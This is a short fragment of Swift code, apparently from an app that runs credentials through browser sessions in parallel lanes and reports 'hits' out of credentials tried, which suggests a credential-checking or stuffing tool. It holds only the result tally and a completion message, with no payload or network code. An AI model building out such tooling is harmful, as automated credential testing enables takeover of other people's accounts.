        let totalSuccess = enabledSessions.reduce(0) { $0 + $1.rcrSuccessCount }
        let totalTried = laneStates.reduce(0) { $0 + $1.credentials.count }
        ParkedSessionStore.shared.markRunFinished()
        browserViewModel?.showToast("Dual RCR complete — \(totalSuccess) hits / \(totalTried) tried")
        browserViewModel?.offerNeedsReviewSummaryIfNeeded()
    }
}
